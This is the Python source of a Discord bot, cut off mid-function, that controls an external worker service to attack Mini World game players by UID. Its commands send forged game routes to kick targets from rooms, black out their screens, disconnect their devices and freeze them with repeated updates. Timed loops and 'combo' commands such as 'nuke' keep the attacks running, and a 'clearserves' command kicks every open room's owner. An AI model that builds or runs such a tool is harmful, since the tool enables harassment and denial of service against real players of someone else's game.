import discord
from discord.ext import commands
import requests
import os
import json
import re
import time
import asyncio
from groq import Groq

DISCORD_TOKEN = os.getenv("DISCORD_TOKEN")
GROQ_KEY = os.getenv("GROQ_API_KEY")
WORKER_URL = os.getenv("WORKER_URL", "https://mini-worldmap.apiminiworld.workers.dev")

# ===================== CONFIGURAÇÃO =====================
ADMIN_IDS = {
    1269500476995407945,   # <-- TROQUE PELO SEU DISCORD ID
}

PROTECTED_FILE = "protegidos.json"
STAFF_FILE = "staff.json"

PROTECTED_UIDS = set()
STAFF_IDS = set()
HOLDS = {}

intents = discord.Intents.default()
intents.message_content = True
bot = commands.Bot(command_prefix="!", intents=intents, help_command=None)
groq_client = Groq(api_key=GROQ_KEY) if GROQ_KEY else None

# ===================== UTILIDADES =====================
def normalizar_uid(uid: str) -> str:
    uid = str(uid).strip()
    if not re.fullmatch(r"\d{6,12}", uid):
        raise ValueError(f"UID inválido: `{uid}` (só dígitos, 6–12)")
    if len(uid) == 9 and not uid.startswith("1"):
        return "1" + uid
    return uid

def parse_duracao(s: str) -> int:
    if not s:
        return 0
    s = str(s).strip().lower()
    m = re.fullmatch(r"(\d+)\s*([smhd]?)", s)
    if not m:
        raise ValueError(f"Duração inválida: `{s}` (ex: 30s, 20m, 1h, 2d)")
    n = int(m.group(1))
    return n * {"s": 1, "m": 60, "h": 3600, "d": 86400}[m.group(2) or "s"]

def fmt_duracao(seg: int) -> str:
    if seg <= 0:
        return "0s"
    partes = []
    for nome, f in (("d", 86400), ("h", 3600), ("m", 60), ("s", 1)):
        if seg >= f:
            q, seg = divmod(seg, f)
            partes.append(f"{q}{nome}")
    return " ".join(partes) or "0s"

def ok(v):
    if v is None:
        return "sucesso"
    if isinstance(v, (dict, list)):
        return "sucesso"
    return v

def sanitizar(obj):
    if obj is None:
        return "sucesso"
    if isinstance(obj, list):
        return [sanitizar(x) for x in obj]
    if isinstance(obj, dict):
        proibidas = {"enviado", "resposta", "raw", "bruto", "extend_data", "auth", "token", "mmsum", "cthash"}
        return {k: sanitizar(v) for k, v in obj.items() if k not in proibidas}
    return obj

def get_worker(path: str, params: dict = None, timeout: int = 35):
    try:
        r = requests.get(f"{WORKER_URL}{path}", params=params or {}, timeout=timeout)
        try:
            data = r.json()
        except ValueError:
            return None, f"HTTP {r.status_code} — resposta inválida"
        if isinstance(data, dict) and data.get("erro"):
            return data, data["erro"]
        return data, None
    except requests.exceptions.Timeout:
        return None, f"Timeout após {timeout}s"
    except Exception as e:
        return None, f"Falha de rede: {type(e).__name__}"

def bloco_seguro(texto: str, lang: str = "json", max_blocos: int = 4):
    if not texto:
        return []
    blocos = [texto[i:i+1900] for i in range(0, len(texto), 1900)]
    out = [f"```{lang}\n{b}\n```" for b in blocos[:max_blocos]]
    if len(blocos) > max_blocos:
        out.append(f"⚠️ Resposta longa. Mostrando {max_blocos} blocos.")
    return out

async def enviar_erro(ctx, msg):
    e = discord.Embed(title="❌ Erro", description=str(msg)[:2000], color=discord.Color.red())
    await ctx.send(embed=e)

def sala_ou_none(x):
    if isinstance(x, dict) and x.get("roomname"):
        return x
    return None

def url_avatar(head_id):
    if not head_id or head_id == "sucesso":
        return None
    return f"http://ak-hwavatar.miniworldgame.com/avatar/{head_id}.png"

def esta_em_sala(uid: str):
    data, erro = get_worker("/rpc/estado", {"uin": uid})
    if data is None:
        return False, None, erro
    sala = sala_ou_none(data.get("sala"))
    return bool(data.get("emJogo") and sala), sala, None

def pegar_nome(uid: str) -> str:
    data, _ = get_worker("/perfil", {"uin": uid}, timeout=12)
    if data and data.get("nick") and data.get("nick") != "Desconhecido":
        return str(data["nick"])
    data2, _ = get_worker("/rpc/estado", {"uin": uid}, timeout=12)
    if data2 and data2.get("nick"):
        return str(data2["nick"])
    return uid

# ===================== PERMISSÕES =====================
def carregar_protegidos():
    global PROTECTED_UIDS
    if os.path.exists(PROTECTED_FILE):
        try:
            with open(PROTECTED_FILE, "r", encoding="utf-8") as f:
                PROTECTED_UIDS = set(str(x) for x in json.load(f))
        except Exception:
            PROTECTED_UIDS = set()
    else:
        PROTECTED_UIDS = set()

def salvar_protegidos():
    with open(PROTECTED_FILE, "w", encoding="utf-8") as f:
        json.dump(sorted(list(PROTECTED_UIDS)), f, indent=2)

def carregar_staff():
    global STAFF_IDS
    if os.path.exists(STAFF_FILE):
        try:
            with open(STAFF_FILE, "r", encoding="utf-8") as f:
                STAFF_IDS = set(int(x) for x in json.load(f))
        except Exception:
            STAFF_IDS = set()
    else:
        STAFF_IDS = set()

def salvar_staff():
    with open(STAFF_FILE, "w", encoding="utf-8") as f:
        json.dump(sorted(list(STAFF_IDS)), f, indent=2)

def is_admin(ctx) -> bool:
    return ctx.author.id in ADMIN_IDS

def is_staff(ctx) -> bool:
    return ctx.author.id in ADMIN_IDS or ctx.author.id in STAFF_IDS

def is_protegido(uid: str) -> bool:
    return str(uid) in PROTECTED_UIDS

async def verificar_protegido(ctx, uid: str) -> bool:
    if is_protegido(uid):
        nome = pegar_nome(uid)
        embed = discord.Embed(
            title="🛡️ Jogador Protegido",
            description=f"**{nome}** (`{uid}`) está na whitelist.\nNão é possível usar comandos nele.",
            color=discord.Color.blue()
        )
        await ctx.send(embed=embed)
        return True
    return False

@bot.event
async def on_ready():
    carregar_protegidos()
    carregar_staff()
    print(f"✅ Bot online como {bot.user}")
    print(f"🛡️ {len(PROTECTED_UIDS)} protegidos | 👥 {len(STAFF_IDS)} staff")

# ===================== STAFF (só dono) =====================
@bot.command(name="addstaff", help="Libera uma pessoa para gerenciar a whitelist (só dono)")
async def addstaff(ctx, membro: discord.Member):
    if not is_admin(ctx):
        return await enviar_erro(ctx, "Apenas o dono pode gerenciar staff.")

    if membro.id in ADMIN_IDS:
        return await ctx.send("Essa pessoa já é dona do bot.")
    if membro.id in STAFF_IDS:
        return await ctx.send(f"**{membro.display_name}** já é staff.")

    STAFF_IDS.add(membro.id)
    salvar_staff()

    embed = discord.Embed(title="👥 Staff adicionado", color=discord.Color.green())
    embed.add_field(name="Usuário", value=membro.mention, inline=True)
    embed.add_field(name="Agora pode usar", value="`!whis`  `!unwhis`  `!whislist`", inline=False)
    await ctx.send(embed=embed)

@bot.command(name="removestaff", help="Remove a permissão de staff de uma pessoa (só dono)")
async def removestaff(ctx, membro: discord.Member):
    if not is_admin(ctx):
        return await enviar_erro(ctx, "Apenas o dono pode gerenciar staff.")

    if membro.id not in STAFF_IDS:
        return await ctx.send(f"**{membro.display_name}** não é staff.")

    STAFF_IDS.discard(membro.id)
    salvar_staff()
    await ctx.send(f"👥 **{membro.display_name}** foi removido da staff.")

@bot.command(name="stafflist", help="Mostra quem tem permissão para usar a whitelist (só dono)")
async def stafflist(ctx):
    if not is_admin(ctx):
        return await enviar_erro(ctx, "Apenas o dono pode ver a lista de staff.")

    embed = discord.Embed(title="👥 Staff da Whitelist", color=discord.Color.blue())
    if not STAFF_IDS:
        embed.description = "Nenhum staff no momento."
    else:
        for sid in list(STAFF_IDS)[:20]:
            membro = ctx.guild.get_member(sid) if ctx.guild else None
            nome = membro.display_name if membro else f"ID {sid}"
            embed.add_field(name=nome, value=f"`{sid}`", inline=True)
    await ctx.send(embed=embed)

# ===================== WHITELIST (dono + staff) =====================
@bot.command(name="whis", help="Adiciona um UID na lista de protegidos (Staff)")
async def whis(ctx, uid: str):
    if not is_staff(ctx):
        return await enviar_erro(ctx, "Você não tem permissão para usar a whitelist.")

    try:
        uid = normalizar_uid(uid)
    except ValueError as e:
        return await enviar_erro(ctx, e)

    if uid in PROTECTED_UIDS:
        return await ctx.send(f"⚠️ `{uid}` já está protegido.")

    PROTECTED_UIDS.add(uid)
    salvar_protegidos()
    nome = pegar_nome(uid)

    embed = discord.Embed(title="🛡️ UID Protegido", color=discord.Color.green())
    embed.add_field(name="Jogador", value=f"**{nome}**", inline=True)
    embed.add_field(name="UID", value=uid, inline=True)
    embed.add_field(name="Por", value=ctx.author.mention, inline=True)
    await ctx.send(embed=embed)

@bot.command(name="unwhis", help="Remove um UID da lista de protegidos (Staff)")
async def unwhis(ctx, uid: str):
    if not is_staff(ctx):
        return await enviar_erro(ctx, "Você não tem permissão para usar a whitelist.")

    try:
        uid = normalizar_uid(uid)
    except ValueError as e:
        return await enviar_erro(ctx, e)

    if uid not in PROTECTED_UIDS:
        return await ctx.send(f"⚠️ `{uid}` não está na whitelist.")

    PROTECTED_UIDS.discard(uid)
    salvar_protegidos()
    nome = pegar_nome(uid)

    embed = discord.Embed(title="🛡️ Proteção removida", color=discord.Color.orange())
    embed.add_field(name="Jogador", value=f"**{nome}**", inline=True)
    embed.add_field(name="UID", value=uid, inline=True)
    await ctx.send(embed=embed)

@bot.command(name="whislist", help="Mostra todos os UIDs que estão protegidos (Staff)")
async def whislist(ctx):
    if not is_staff(ctx):
        return await enviar_erro(ctx, "Você não tem permissão para ver a whitelist.")

    if not PROTECTED_UIDS:
        return await ctx.send("A whitelist está vazia.")

    embed = discord.Embed(title=f"🛡️ Whitelist ({len(PROTECTED_UIDS)} protegidos)", color=discord.Color.blue())
    for uid in list(PROTECTED_UIDS)[:25]:
        nome = pegar_nome(uid)
        embed.add_field(name=nome, value=f"`{uid}`", inline=True)
    if len(PROTECTED_UIDS) > 25:
        embed.set_footer(text=f"Mostrando 25 de {len(PROTECTED_UIDS)}")
    await ctx.send(embed=embed)

# ===================== SALAS =====================
@bot.group(name="rooms", invoke_without_command=True, help="Comandos relacionados a salas")
async def rooms(ctx):
    embed = discord.Embed(title="🏠 Comandos de Salas", color=discord.Color.blue())
    embed.add_field(name="!rooms all", value="Lista todas as salas abertas no momento", inline=False)
    embed.add_field(name="!rooms map <map_type>", value="Lista as salas de um mapa específico", inline=False)
    embed.add_field(name="!rooms maps", value="Lista todos os map_type (UID do mapa) + nomes para facilitar o uso", inline=False)
    embed.add_field(name="!rooms owners", value="Mostra todos os donos das salas que estão abertas agora", inline=False)
    await ctx.send(embed=embed)

@rooms.command(name="all", help="Lista todas as salas abertas no momento")
async def rooms_all(ctx):
    await ctx.send("🔍 Buscando todas as salas...")
    data, erro = get_worker("/todas")
    if data is None:
        return await enviar_erro(ctx, erro)

    lista = data.get("list") or []
    embed = discord.Embed(title=f"🏠 Salas abertas ({len(lista)})", color=discord.Color.green())
    if not lista:
        embed.description = "Nenhuma sala aberta agora."
    else:
        for s in lista[:12]:
            if not isinstance(s, dict):
                continue
            embed.add_field(
                name=str(ok(s.get("room_name")) or "Sem nome"),
                value=(
                    f"Dono: **{ok(s.get('uname'))}** (`{ok(s.get('uin'))}`)\n"
                    f"Jogadores: **{ok(s.get('cur_count'))}/{ok(s.get('max_count'))}**\n"
                    f"Mapa: `{ok(s.get('map_type'))}`"
                ),
                inline=False
            )
        if len(lista) > 12:
            embed.set_footer(text=f"Mostrando 12 de {len(lista)}")
    await ctx.send(embed=embed)

@rooms.command(name="map", help="Lista as salas de um mapa específico usando o map_type")
async def rooms_map(ctx, map_type: str):
    await ctx.send(f"🔍 Buscando salas do mapa `{map_type}`...")
    data, erro = get_worker("/mapa", {"map_type": map_type})
    if data is None:
        return await enviar_erro(ctx, erro)

    lista = data.get("roomlist") or []
    embed = discord.Embed(title=f"🗺️ Mapa {map_type} ({len(lista)})", color=discord.Color.green())
    if not lista:
        embed.description = "Nenhuma sala neste mapa agora."
    else:
        for s in lista[:12]:
            if not isinstance(s, dict):
                continue
            embed.add_field(
                name=str(ok(s.get("room_name")) or "Sem nome"),
                value=(
                    f"Dono: **{ok(s.get('uname'))}** (`{ok(s.get('uin'))}`)\n"
                    f"Jogadores: **{ok(s.get('cur_count'))}/{ok(s.get('max_count'))}**"
                ),
                inline=False
            )
    await ctx.send(embed=embed)

@rooms.command(name="maps", help="Lista todos os map_type e nomes dos mapas abertos para usar no !rooms map")
async def rooms_maps(ctx):
    await ctx.send("🔍 Buscando mapas abertos agora...")
    data, erro = get_worker("/todas")
    if data is None:
        return await enviar_erro(ctx, erro)

    lista = data.get("list") or []
    mapas = {}
    for s in lista:
        if not isinstance(s, dict):
            continue
        map_type = str(s.get("map_type") or "").strip()
        if not map_type:
            continue
        nome = s.get("map_name") or s.get("room_name") or "Sem nome"
        if map_type not in mapas:
            mapas[map_type] = {"nome": nome, "salas": 1, "jogadores": int(s.get("cur_count") or 0)}
        else:
            mapas[map_type]["salas"] += 1
            mapas[map_type]["jogadores"] += int(s.get("cur_count") or 0)

    if not mapas:
        return await ctx.send("Nenhum mapa encontrado no momento.")

    ordenados = sorted(mapas.items(), key=lambda x: x[1]["salas"], reverse=True)
    embed = discord.Embed(
        title=f"🗺️ Mapas abertos agora ({len(ordenados)})",
        description="Use o **map_type** no comando:\n`!rooms map <map_type>`",
        color=discord.Color.green()
    )
    for map_type, info in ordenados[:25]:
        embed.add_field(
            name=info["nome"][:40],
            value=f"**map_type:** `{map_type}`\nSalas: **{info['salas']}** | Jogadores: **{info['jogadores']}**",
            inline=True
        )
    await ctx.send(embed=embed)

@rooms.command(name="owners", help="Lista todos os donos das salas que estão abertas agora")
async def rooms_owners(ctx):
    await ctx.send("🔍 Buscando donos de todas as salas...")
    data, erro = get_worker("/todas")
    if data is None:
        return await enviar_erro(ctx, erro)

    lista = data.get("list") or []
    donos = {}
    for s in lista:
        if isinstance(s, dict) and s.get("uin"):
            donos[str(s["uin"])] = {
                "nick": s.get("uname") or "?",
                "sala": s.get("room_name") or "?"
            }

    if not donos:
        return await ctx.send("Nenhum dono encontrado.")

    embed = discord.Embed(title=f"👑 Donos de sala ({len(donos)})", color=discord.Color.gold())
    for uin, info in list(donos.items())[:20]:
        embed.add_field(name=info["nick"], value=f"UID: `{uin}`\nSala: {info['sala']}", inline=True)
    await ctx.send(embed=embed)

# ===================== PERFIL / STATUS / GRUPOS =====================
@bot.command(name="profile", help="Mostra o perfil completo de um jogador do Mini World")
async def profile(ctx, uid: str):
    try:
        uid = normalizar_uid(uid)
    except ValueError as e:
        return await enviar_erro(ctx, e)

    nome = pegar_nome(uid)
    await ctx.send(f"🔍 Buscando perfil de **{nome}** (`{uid}`)...")
    data, erro = get_worker("/perfil", {"uin": uid})
    if data is None:
        return await enviar_erro(ctx, erro)

    g = data.get("gender")
    try:
        g = int(g) if g is not None else 0
    except:
        g = 0
    genero = {1: "Masculino", 2: "Feminino"}.get(g, "Outro")

    embed = discord.Embed(
        title=f"👤 {ok(data.get('nick'))}",
        description=str(ok(data.get("mood")) or "Sem status"),
        color=discord.Color.blue()
    )
    url_img = url_avatar(data.get("head_id"))
    if url_img:
        embed.set_thumbnail(url=url_img)
    embed.add_field(name="UID", value=f"`{ok(data.get('uin'))}`", inline=True)
    embed.add_field(name="Gênero", value=genero, inline=True)
    embed.add_field(name="País", value=str(ok(data.get("country"))), inline=True)
    embed.add_field(name="VIP", value=f"Nível {ok(data.get('vip_level'))}", inline=True)
    embed.add_field(name="Head ID", value=str(ok(data.get("head_id"))), inline=True)
    embed.add_field(name="Moldura", value=str(ok(data.get("head_frame_id"))), inline=True)
    await ctx.send(embed=embed)

@bot.command(name="status", help="Mostra se o jogador está em alguma sala e qual é a sala")
async def status(ctx, uid: str):
    try:
        uid = normalizar_uid(uid)
    except ValueError as e:
        return await enviar_erro(ctx, e)

    nome = pegar_nome(uid)
    await ctx.send(f"🎮 Consultando estado de **{nome}** (`{uid}`)...")
    data, erro = get_worker("/rpc/estado", {"uin": uid})
    if data is None:
        return await enviar_erro(ctx, erro)

    sala = sala_ou_none(data.get("sala"))
    if data.get("emJogo") and sala:
        embed = discord.Embed(title=f"🟢 {nome} está em jogo", color=discord.Color.green())
        embed.add_field(name="Sala", value=str(ok(sala.get("roomname"))), inline=True)
        embed.add_field(name="Jogadores", value=f"{ok(sala.get('curPlayerNum'))}/{ok(sala.get('maxPlayerNum'))}", inline=True)
        embed.add_field(name="Host?", value="Sim" if sala.get("isHost") else "Não", inline=True)
        await ctx.send(embed=embed)
    else:
        embed = discord.Embed(title=f"🔴 {nome} está fora de sala", color=discord.Color.red())
        embed.add_field(name="UID", value=uid, inline=True)
        await ctx.send(embed=embed)

@bot.command(name="groups", help="Lista os grupos da conta configurada no Worker")
async def groups(ctx):
    await ctx.send("🔍 Buscando grupos...")
    data, erro = get_worker("/grupos")
    if data is None:
        return await enviar_erro(ctx, erro)

    lista = data.get("data") or []
    embed = discord.Embed(title=f"👥 Grupos ({len(lista)})", color=discord.Color.purple())
    if not lista:
        embed.description = "Nenhum grupo encontrado."
    else:
        for g in lista[:8]:
            if not isinstance(g, dict):
                continue
            nome = ok(g.get("group_name") or g.get("name")) or "Sem nome"
            gid = ok(g.get("group_id") or g.get("id"))
            membros = ok(g.get("members_num") or len(g.get("members") or []))
            embed.add_field(name=str(nome), value=f"ID: `{gid}`\nMembros: {membros}", inline=False)
    await ctx.send(embed=embed)

# ===================== KICK / TELA =====================
@bot.command(name="kick", help="Expulsa o jogador da sala atual (1 vez)")
async def kick(ctx, uid: str):
    try:
        uid = normalizar_uid(uid)
    except ValueError as e:
        return await enviar_erro(ctx, e)
    if await verificar_protegido(ctx, uid):
        return

    nome = pegar_nome(uid)
    await ctx.send(f"👢 Enviando kick para **{nome}** (`{uid}`)...")
    data, erro = get_worker("/rpc/kick", {"alvo": uid}, timeout=45)
    if data is None:
        return await enviar_erro(ctx, erro)

    embed = discord.Embed(title=f"👢 Kick → {nome}", color=discord.Color.red())
    embed.add_field(name="UID", value=uid, inline=True)
    embed.add_field(name="Resultado", value="Saiu da sala" if data.get("mudou") else "Já estava fora / sem mudança", inline=True)
    embed.add_field(name="Status", value="sucesso", inline=True)
    await ctx.send(embed=embed)

@bot.command(name="tela", help="Envia data.capture (tela preta) no jogador")
async def tela(ctx, uid: str):
    try:
        uid = normalizar_uid(uid)
    except ValueError as e:
        return await enviar_erro(ctx, e)
    if await verificar_protegido(ctx, uid):
        return

    nome = pegar_nome(uid)
    await ctx.send(f"⬛ Enviando tela preta para **{nome}** (`{uid}`)...")
    data, erro = get_worker("/rpc/rota", {"rota": "data.capture", "alvo": uid, "corpo": 0}, timeout=40)
    if data is None:
        return await enviar_erro(ctx, erro)

    embed = discord.Embed(title=f"⬛ Tela Preta → {nome}", color=discord.Color.dark_grey())
    embed.add_field(name="UID", value=uid, inline=True)
    embed.add_field(name="Status", value="sucesso", inline=True)
    await ctx.send(embed=embed)

@bot.command(name="kicktela", help="Envia tela preta + kick na sequência (1 vez)")
async def kicktela(ctx, uid: str):
    try:
        uid = normalizar_uid(uid)
    except ValueError as e:
        return await enviar_erro(ctx, e)
    if await verificar_protegido(ctx, uid):
        return

    nome = pegar_nome(uid)
    await ctx.send(f"⬛👢 Enviando tela preta + kick para **{nome}** (`{uid}`)...")
    get_worker("/rpc/rota", {"rota": "data.capture", "alvo": uid, "corpo": 0}, timeout=25)
    data, erro = get_worker("/rpc/kick", {"alvo": uid}, timeout=40)

    embed = discord.Embed(title=f"⬛👢 Tela Preta + Kick → {nome}", color=discord.Color.dark_red())
    embed.add_field(name="UID", value=uid, inline=True)
    embed.add_field(name="Status", value="sucesso" if data else f"erro: {erro}", inline=True)
    await ctx.send(embed=embed)

# ===================== HOLDS =====================
def ms_para_seg(ms: int) -> float:
    """Converte milissegundos em segundos, com piso de 200ms."""
    return max(0.2, float(ms) / 1000.0)

async def _hold_task(ctx, uid, nome, duracao_s, intervalo_ms, usar_tela=False):
    inicio = time.monotonic()
    envios = 0
    cancelado = False
    tipo = "KickTelaHold" if usar_tela else "KickHold"
    try:
        while time.monotonic() - inicio < duracao_s:
            if is_protegido(uid):
                break
            if usar_tela:
                get_worker("/rpc/rota", {"rota": "data.capture", "alvo": uid, "corpo": 0}, timeout=20)
            get_worker("/rpc/kick", {"alvo": uid}, timeout=35)
            envios += 1
            await asyncio.sleep(ms_para_seg(intervalo_ms))
    except asyncio.CancelledError:
        cancelado = True
        raise
    finally:
        HOLDS.pop(uid, None)
        try:
            await ctx.send(f"{'🛑' if cancelado else '✅'} **{tipo}** finalizado → **{nome}** | Envios: {envios}")
        except Exception:
            pass

@bot.command(name="kickhold", help="Fica dando kick no jogador repetidamente até o tempo acabar")
async def kickhold(ctx, uid: str, duracao: str, intervalo: int = 3000):
    try:
        uid = normalizar_uid(uid)
        seg = parse_duracao(duracao)
        intervalo = max(200, min(int(intervalo), 60000))
    except ValueError as e:
        return await enviar_erro(ctx, e)
    if await verificar_protegido(ctx, uid):
        return
    if uid in HOLDS:
        return await enviar_erro(ctx, f"Já existe hold ativo para `{uid}`")

    nome = pegar_nome(uid)
    await ctx.send(
        f"🔁 **KickHold** em **{nome}** (`{uid}`) por **{fmt_duracao(seg)}** (a cada {intervalo}ms)\n"
        f"Não para até o tempo acabar.\nPara cancelar: `!stop {uid}`"
    )
    HOLDS[uid] = asyncio.create_task(_hold_task(ctx, uid, nome, seg, intervalo, False))

@bot.command(name="kicktelahold", help="Fica mandando tela preta + kick repetidamente até o tempo acabar")
async def kicktelahold(ctx, uid: str, duracao: str, intervalo: int = 3000):
    try:
        uid = normalizar_uid(uid)
        seg = parse_duracao(duracao)
        intervalo = max(200, min(int(intervalo), 60000))
    except ValueError as e:
        return await enviar_erro(ctx, e)
    if await verificar_protegido(ctx, uid):
        return
    if uid in HOLDS:
        return await enviar_erro(ctx, f"Já existe hold ativo para `{uid}`")

    nome = pegar_nome(uid)
    await ctx.send(
        f"⬛👢 **KickTelaHold** em **{nome}** (`{uid}`) por **{fmt_duracao(seg)}** (a cada {intervalo}ms)\n"
        f"Para cancelar: `!stop {uid}`"
    )
    HOLDS[uid] = asyncio.create_task(_hold_task(ctx, uid, nome, seg, intervalo, True))

@bot.command(name="holdstop", help="Para qualquer hold (kickhold ou kicktelahold) ativo no jogador")
async def holdstop(ctx, uid: str):
    try:
        uid = normalizar_uid(uid)
    except ValueError as e:
        return await enviar_erro(ctx, e)

    task = HOLDS.get(uid)
    if not task:
        return await enviar_erro(ctx, f"Nenhum hold ativo para `{uid}`")

    nome = pegar_nome(uid)
    task.cancel()
    HOLDS.pop(uid, None)
    await ctx.send(f"🛑 Hold cancelado → **{nome}**")

# ===================== MOTOR DE COMBOS =====================
# Cada combo é uma lista de rotas enviadas em sequência. "kick" usa o
# /rpc/kick (que lê estado antes e depois); o resto vai por /rpc/rota.
COMBOS = {
    # nome curto -> (rotas em ordem, descrição)
    "charge":  (["data.update", "data.update", "data.update", "gm.kick"], "3x data.update + kick"),
    "carga":   (["data.update", "data.update", "data.update", "gm.kick"], "3x data.update + kick"),
    "rec":     (["data.update", "gm.kick"], "1x data.update + kick"),
    "cr":      (["data.update", "data.capture", "gm.kick"], "data.update + tela preta + kick"),
    "chaos":   (["data.update", "data.capture", "data.update", "gm.kick"], "recarga + tela + recarga + kick"),
    "full":    (["data.capture", "data.update", "gm.kick", "device_limit_kick"], "tela + recarga + kick + desconexão"),
    "nuke":    (["data.capture", "data.update", "data.capture", "gm.kick", "device_limit_kick"], "combo máximo"),
    "lag":     (["data.update"] * 5, "5x data.update seguidos (trava a tela)"),
    "tela":    (["data.capture"], "tela preta só"),
    "kick":    (["gm.kick"], "kick só"),
    "dc":      (["device_limit_kick"], "desconecta o dispositivo"),
    "mail":    (["mail.update", "data.update"], "recarrega correio + dados"),
    "loja":    (["mapstore.update", "mapbag.update"], "recarrega loja e mochila"),
}

def executar_combo(uid: str, rotas: list) -> int:
    """Roda uma sequência de rotas. Devolve quantas foram enviadas."""
    n = 0
    for rota in rotas:
        if is_protegido(uid):
            break
        if rota in ("gm.kick", "kick"):
            get_worker("/rpc/kick", {"alvo": uid}, timeout=35)
        else:
            get_worker("/rpc/rota", {"rota": rota, "alvo": uid, "corpo": 0}, timeout=25)
        n += 1
    return n

async def _combo_loop(ctx, uid, nome, rotas, duracao_s, ms):
    """Repete o combo até o tempo acabar, com intervalo em milissegundos."""
    inicio = time.monotonic()
    rodadas = 0
    envios = 0
    try:
        while time.monotonic() - inicio < duracao_s:
            if is_protegido(uid):
                break
            envios += executar_combo(uid, rotas)
            rodadas += 1
            await asyncio.sleep(ms_para_seg(ms))
    except asyncio.CancelledError:
        raise
    finally:
        HOLDS.pop(uid, None)
        try:
            await ctx.send(
                f"✅ **Combo finalizado** → **{nome}** | "
                f"Rodadas: {rodadas} | Envios: {envios}")
        except Exception:
            pass

async def _iniciar_combo(ctx, uid, duracao, ms, nome_combo):
    try:
        uid = normalizar_uid(uid)
        seg = parse_duracao(duracao)
        ms = max(200, min(int(ms), 60000))
    except ValueError as e:
        return await enviar_erro(ctx, e)

    if await verificar_protegido(ctx, uid):
        return
    if uid in HOLDS:
        return await enviar_erro(ctx, f"Já existe algo ativo para `{uid}` — use `!stop {uid}`")

    rotas, desc = COMBOS[nome_combo]
    nome = pegar_nome(uid)
    await ctx.send(
        f"⚡ **{nome_combo}** → **{nome}** (`{uid}`)\n"
        f"{desc}\n"
        f"Duração: **{fmt_duracao(seg)}** | Intervalo: **{ms}ms**\n"
        f"Para parar: `!stop {uid}`")
    HOLDS[uid] = asyncio.create_task(
        _combo_loop(ctx, uid, nome, rotas, seg, ms))

@bot.command(name="charge", help="Combo: data.update x3 + kick, repetido. Ex: !charge <uid> <tempo> <ms>")
async def charge(ctx, uid: str, duracao: str = "30s", ms: int = 500):
    await _iniciar_combo(ctx, uid, duracao, ms, "charge")

@bot.command(name="carga", help="Igual ao !charge")
async def carga(ctx, uid: str, duracao: str = "30s", ms: int = 500):
    await _iniciar_combo(ctx, uid, duracao, ms, "charge")

@bot.command(name="cr", help="Combo curto: data.update + tela + kick")
async def cr(ctx, uid: str, duracao: str = "30s", ms: int = 500):
    await _iniciar_combo(ctx, uid, duracao, ms, "cr")

@bot.command(name="chaos", help="Combo: recarga + tela + recarga + kick")
async def chaos(ctx, uid: str, duracao: str = "30s", ms: int = 500):
    await _iniciar_combo(ctx, uid, duracao, ms, "chaos")

@bot.command(name="full", help="Combo: tela + recarga + kick + desconexão")
async def full(ctx, uid: str, duracao: str = "30s", ms: int = 800):
    await _iniciar_combo(ctx, uid, duracao, ms, "full")

@bot.command(name="nuke", help="Combo máximo: tela+recarga+tela+kick+desconexão")
async def nuke(ctx, uid: str, duracao: str = "30s", ms: int = 800):
    await _iniciar_combo(ctx, uid, duracao, ms, "nuke")

@bot.command(name="lag", help="Trava a tela: data.update repetido. Ex: !lag <uid> <tempo> <ms>")
async def lag(ctx, uid: str, duracao: str = "20s", ms: int = 300):
    await _iniciar_combo(ctx, uid, duracao, ms, "lag")

@bot.command(name="stop", help="Para qualquer combo/hold ativo no jogador")
async def stop(ctx, uid: str):
    try:
        uid = normalizar_uid(uid)
    except ValueError as e:
        return await enviar_erro(ctx, e)
    task = HOLDS.get(uid)
    if not task:
        return await enviar_erro(ctx, f"Nada ativo para `{uid}`")
    nome = pegar_nome(uid)
    task.cancel()
    HOLDS.pop(uid, None)
    await ctx.send(f"🛑 Parado → **{nome}**")

@bot.command(name="combos", help="Lista os combos disponíveis")
async def combos(ctx):
    embed = discord.Embed(
        title="⚡ Combos",
        description="Use `!<combo> <uid> <tempo> <ms>` — exemplo: `!charge 1116617097 30s 500`",
        color=discord.Color.gold())
    vistos = set()
    for nome_combo, (rotas, desc) in COMBOS.items():
        if desc in vistos:
            continue
        vistos.add(desc)
        embed.add_field(
            name=f"`!{nome_combo}`",
            value=f"{desc}\n*{len(rotas)} rota(s) por rodada*",
            inline=False)
    embed.set_footer(text="Tempo: 30s, 5m, 1h | ms: milissegundos entre rodadas (mín 200)")
    await ctx.send(embed=embed)

# ===================== CLEARSERVES =====================
@bot.command(name="clearserves", help="Kicka todos os donos de salas abertas (incluindo cloud). Respeita a whitelist.")
async def clearserves(ctx):
    await ctx.send("🔍 Buscando donos de salas (normais + cloud) e enviando kick...\nProtegidos serão ignorados.")

    data, erro = get_worker("/todas")
    if data is None:
        return await enviar_erro(ctx, erro)

    lista = data.get("list") or []
    uids = {str(s["uin"]) for s in lista if isinstance(s, dict) and s.get("uin")}

    if not uids:
        return await ctx.send("Nenhum dono encontrado.")

    sucesso = ignorados = falha = 0
    for uid in list(uids)[:50]:
        if is_protegido(uid):
            ignorados += 1
            continue
        d, _ = get_worker("/rpc/kick", {"alvo": uid}, timeout=25)
        if d is None:
            falha += 1
        else:
            sucesso += 1
        await asyncio.sleep(0.55)

    embed = discord.Embed(title="🧹 ClearServes finalizado", color=discord.Color.red())
    embed.add_field(name="Total de donos", value=str(len(uids)), inline=True)
    embed.add_field(name="Kicks com sucesso", value=str(sucesso), inline=True)
    embed.add_field(name="Protegidos ignorados", value=str(ignorados), inline=True)
    embed.add_field(name="Falhas", value=str(falha), inline=True)
    embed.set_footer(text="Inclui salas normais e cloud room")
    await ctx.send(embed=embed)

# ===================== OUTROS =====================
@bot.command(name="route", help="Envia uma rota livre (ex: data.capture, gm.kick) para o jogador")
async def route(ctx, rota: str, uid: str):
    try:
        uid = normalizar_uid(uid)
    except ValueError as e:
        return await enviar_erro(ctx, e)
    if await verificar_protegido(ctx, uid):
        return

    nome = pegar_nome(uid)
    await ctx.send(f"📡 Enviando `{rota}` para **{nome}**...")
    data, erro = get_worker("/rpc/rota", {"rota": rota, "alvo": uid, "corpo": 0}, timeout=40)
    if data is None:
        return await enviar_erro(ctx, erro)

    embed = discord.Embed(title=f"📡 Rota enviada → {nome}", color=discord.Color.blurple())
    embed.add_field(name="Rota", value=rota, inline=True)
    embed.add_field(name="Status", value="sucesso", inline=True)
    await ctx.send(embed=embed)

@bot.command(name="raw", help="Mostra o JSON sanitizado de qualquer rota do Worker")
async def raw(ctx, *, caminho: str):
    if not caminho.startswith("/"):
        caminho = "/" + caminho
    await ctx.send(f"📦 Consultando `{caminho}`...")
    try:
        r = requests.get(f"{WORKER_URL}{caminho}", timeout=30)
        texto = r.text or "(vazio)"
        try:
